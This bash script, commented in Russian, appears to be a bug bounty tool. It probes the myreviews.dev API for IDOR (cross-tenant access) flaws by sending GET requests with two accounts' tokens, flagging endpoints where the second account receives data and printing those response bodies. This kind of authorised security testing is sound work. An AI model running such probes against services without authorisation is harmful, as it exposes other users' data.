#!/usr/bin/env bash
# idor_probe.sh — READ-ONLY проба Tenant Isolation (IDOR) между двумя аккаунтами.
#
# Принцип: каждый кабинетный эндпоинт вызывается дважды —
#   (1) под владельцем объекта (ACC1), чтобы знать эталонный ответ;
#   (2) под посторонним аккаунтом (ACC2), который объект НЕ должен видеть.
# Сравниваем код и объём. 200 + осмысленные данные у ACC2 = кандидат в уязвимость.
#
# Ничего не изменяет: только GET. Пауза между запросами — 0.7 с (≤2 RPS).
#
# Usage: bash _tools/idor_probe.sh
set -u

cd "$(dirname "$0")/.." || exit 1
set -a; . ./.env; set +a

H_BB="X-Bug-Bounty: Al_x_Pv"
PAUSE=0.7
T1="$MR_ACC1_JWT"
T2="$MR_ACC2_JWT"

# объекты аккаунта #1
F1=96981          # Test-user (type=5) — владелец ACC1
F2=96978          # Bug-Bounty (type=1) — владелец ACC1
S1=2009           # опрос ACC1 (user_id=44021, published)

probe() {
  local label="$1" url="$2"
  local c1 b1 c2 b2
  c1=$(curl -s -o /tmp/i1.bin -w '%{http_code}' -g -H "Authorization: Bearer $T1" -H "$H_BB" "$url")
  b1=$(stat -c %s /tmp/i1.bin 2>/dev/null)
  cp /tmp/i1.bin /tmp/i1.save 2>/dev/null
  sleep $PAUSE
  c2=$(curl -s -o /tmp/i2.bin -w '%{http_code}' -g -H "Authorization: Bearer $T2" -H "$H_BB" "$url")
  b2=$(stat -c %s /tmp/i2.bin 2>/dev/null)

  local verdict="?"
  if [ "$c2" = "200" ] && [ "${b2:-0}" -gt 20 ]; then
    verdict="!! CANDIDATE"
  elif [ "$c2" = "403" ] || [ "$c2" = "404" ] || [ "$c2" = "401" ]; then
    verdict="ok (denied $c2)"
  fi
  printf '%-46s acc1=%s/%-7s acc2=%s/%-7s %s\n' "$label" "$c1" "$b1" "$c2" "$b2" "$verdict"
  sleep $PAUSE
}

echo "=== READ-ONLY IDOR PROBE $(date -Is) ==="
echo "ACC1=44021  ACC2=44088   firm=$F1,$F2  survey=$S1"
echo "-----------------------------------------------------------------------------"

probe "firm/access?id=$F1&level=view"   "https://myreviews.dev/v1/firm/access?id=$F1&level=view"
probe "firm/access?id=$F1&level=edit"   "https://myreviews.dev/v1/firm/access?id=$F1&level=edit"
probe "firm/tags?id=$F1"                "https://myreviews.dev/v1/firm/tags?id=$F1"
probe "review/index?firm_id=$F1"        "https://myreviews.dev/v1/review/index?page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F1"
probe "firm/get-counts-data?id=$F1"     "https://myreviews.dev/v1/firm/get-counts-data?id=$F1&period=1&from=06.11.2026&to=04.12.2026"
probe "firm/get-line-chart?id=$F1"      "https://myreviews.dev/v1/firm/get-line-chart?id=$F1&period=1&service=0&from=06.11.2026&to=04.12.2026&rating=1"
probe "firm/get-pie-chart?id=$F1"       "https://myreviews.dev/v1/firm/get-pie-chart?id=$F1&period=1&from=06.11.2026&to=04.12.2026"
probe "surveys/$S1"                     "https://myreviews.dev/v1/surveys/$S1"
probe "surveys/$S1/results"             "https://myreviews.dev/v1/surveys/$S1/results?period=all"
probe "survey/responses?id=$S1"         "https://myreviews.dev/v1/survey/responses?id=$S1&page=1&size=20"
probe "surveys/$S1/export?format=csv"   "https://myreviews.dev/v1/surveys/$S1/export?format=csv"
probe "user/get-firm"                   "https://myreviews.dev/v1/user/get-firm"

echo "-----------------------------------------------------------------------------"
echo "!! CANDIDATE = 200 + данные у ACC2. Дальше: смотреть ТЕЛО ответа ACC2,"
echo "   там не должно быть ни одного объекта, созданного ACC1."
echo
echo "--- тела ответов ACC2 по кандидатам ---"
for pair in "surveys/$S1|https://myreviews.dev/v1/surveys/$S1" \
            "firm/tags?id=$F1|https://myreviews.dev/v1/firm/tags?id=$F1" \
            "user/get-firm|https://myreviews.dev/v1/user/get-firm"; do
  label="${pair%%|*}"; url="${pair##*|}"
  echo "### $label (as ACC2):"
  curl -s -g -H "Authorization: Bearer $T2" -H "$H_BB" "$url" | head -c 700
  echo; echo
  sleep $PAUSE
done
